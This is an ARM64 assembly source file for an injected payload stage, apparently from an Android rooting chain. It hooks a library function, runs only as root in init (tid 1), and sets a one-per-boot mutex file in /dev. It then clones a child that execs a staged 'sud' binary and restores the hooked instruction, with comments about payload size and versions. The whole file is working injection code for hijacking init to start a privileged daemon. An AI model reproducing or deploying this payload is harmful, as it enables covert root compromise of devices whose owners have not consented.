    .arch armv8-a

    .include "include.inc"

    .global libcxx_start
    .global libcxx_data
    .global libcxx_len
    .global libcxx_first_inst_copy
    .data


libcxx_data:

mk_entry:
    .asciz "/dev/dfP0"
mk_clone_fail:
    .asciz "/dev/dfC1"
mutex_file:
    .asciz "/dev/df"
mk_fh:
    .asciz "/dev/dfH"
mk_exec:
    .asciz "/dev/dfX0"
mk_exec_fail:
    .asciz "/dev/dfE1"
mk_ws:
    .asciz "/dev/dfws"

    .balign 4
    .global libcxx_ko_target_off
libcxx_ko_target_off:
    .int ko_target - libcxx_data
    .global libcxx_soft_reboot_off
libcxx_soft_reboot_off:
    .int soft_reboot_flag - libcxx_data
soft_reboot_flag:
    .byte 0

    /* The native side uses this 64-byte buffer for the vendor target during
     * patch_ko, then replaces it with the staged sud path before arming.
     * Keeping both labels at one address avoids growing the HZH4 payload. */
sud_path:
ko_target:
    .ascii "/vendor/lib64/libbinderdebug.so\0"
ko_target_end:
    .skip 32, 0

    .align 4

libcxx_start:
    stp x0, x1, [sp, #-16]!
    stp x2, x3, [sp, #-16]!
    stp x4, x5, [sp, #-16]!
    stp x6, x7, [sp, #-16]!
    stp x8, x9, [sp, #-16]!
    stp x26, x27, [sp, #-16]!
    stp x28, x29, [sp, #-16]!
    str x30, [sp, #-16]!
    stp x19, x20, [sp, #-16]!

    // Earliest payload-entry evidence, before the uid/tid gate and mutex.
    mov     x0, -100
    adr     x1, mk_entry
    movl    x2, (O_WRONLY|O_CREAT|O_CLOEXEC)
    mov     x3, #0420
    mov     x8, #SYS_openat
    svc     0

    // The payload only runs as init tid 1 in the default namespace.
    mov     x8, SYS_getuid
    svc     0
    cbnz    w0, return
    mov     x8, SYS_gettid
    svc     0
    cmp     w0, 1
    bne     return

    // One hook execution per boot. Never unlink after a successful birth.
    mov     x0, -100
    adr     x1, mutex_file
    movl    x2, (O_CREAT|O_EXCL|O_CLOEXEC)
    mov     x3, xzr
    mov     x8, #SYS_openat
    svc     0
    tbnz    w0, #31, return

    mov     x0, -100
    adr     x1, mk_fh
    movl    x2, (O_WRONLY|O_CREAT|O_CLOEXEC)
    mov     x3, #0420
    mov     x8, #SYS_openat
    svc     0

    /* HZH4 V10 controlled fallback: retain the full-clone shape that
     * reached dfH in V8, but replace the inline server with immediate exec.
     * This does not assume that clone or vfork caused either physical failure. */
    sub     sp, sp, 16
    mov     x8, SYS_gettid
    svc     0
    str     w0, [sp, 8]
    mov     w9, #200
hk_retry:
    mov     x8, SYS_clone
    add     x4, sp, 8
    mov     x3, xzr
    mov     x2, xzr
    mov     x1, xzr
    movl    x0, (CLONE_CHILD_SETTID | CLONE_CHILD_CLEARTID | SIGCHLD)
    svc     0
    cmp     w0, #0
    bge     hk_ok
    sub     w9, w9, #1
    cbnz    w9, hk_retry

    // All clone retries failed. Restore the temporary ctid frame before
    // returning, publish a distinct failure, and permit no daemon claim.
    add     sp, sp, 16
    mov     x0, -100
    adr     x1, mk_clone_fail
    movl    x2, (O_WRONLY|O_CREAT|O_CLOEXEC)
    mov     x3, #0420
    mov     x8, #SYS_openat
    svc     0
    mov     x0, -100
    adr     x1, mutex_file
    mov     x2, xzr
    mov     x8, #SYS_unlinkat
    svc     0
    b       return
hk_ok:
    str     w0, [sp, 8]
    add     sp, sp, 16
    cbnz    w0, return          // init parent; child continues independently

    // Child: prove this point independently, then immediately exec sud.
    sub     sp, sp, 32
    mov     x0, -100
    adr     x1, mk_exec
    movl    x2, (O_WRONLY|O_CREAT|O_CLOEXEC)
    mov     x3, #0420
    mov     x8, #SYS_openat
    svc     0

    adr     x1, sud_path
    str     x1, [sp]
    str     xzr, [sp, 8]
    mov     x1, sp
    adr     x0, sud_path
    mov     x2, xzr
    mov     x8, #SYS_execve
    svc     0

    // execve returned: preserve its negative errno in dfws and fail closed.
    // Publish dfE1 only after the status write so the native poll cannot race
    // the failure marker and miss the actual execve errno.
    str     w0, [sp, 16]
    mov     x0, -100
    adr     x1, mk_ws
    movl    x2, (O_WRONLY|O_CREAT|O_CLOEXEC)
    mov     x3, #0444
    mov     x8, #SYS_openat
    svc     0
    add     x1, sp, #16
    mov     x2, #4
    mov     x8, #SYS_write
    svc     0
    mov     x0, -100
    adr     x1, mk_exec_fail
    movl    x2, (O_WRONLY|O_CREAT|O_CLOEXEC)
    mov     x3, #0420
    mov     x8, #SYS_openat
    svc     0
    mov     x0, #127
    mov     x8, #SYS_exit
    svc     0

    /* Keep the exact V8 stage size (1328 bytes) without leaving executable
     * padding between the restored instruction and the final jumpback.
     * return + 9 epilogue instructions + first-instruction slot = 1320;
     * the final branch occupies bytes 1324..1327. */
    .org 1284, 0
return:
    ldp x19, x20, [sp], #16
    ldr x30, [sp], #16
    ldp x28, x29, [sp], #16
    ldp x26, x27, [sp], #16
    ldp x8, x9, [sp], #16
    ldp x6, x7, [sp], #16
    ldp x4, x5, [sp], #16
    ldp x2, x3, [sp], #16
    ldp x0, x1, [sp], #16
libcxx_first_inst_copy:
    stp     x29, x30, [sp, #-32]!
    b       end
end:

    /* The second .org is the assembler-enforced size assertion: moving
     * backwards is an error if the payload ever exceeds 1328 bytes. */
    .org 1328, 0
libcxx_end:
libcxx_len:
    .word libcxx_end - libcxx_data
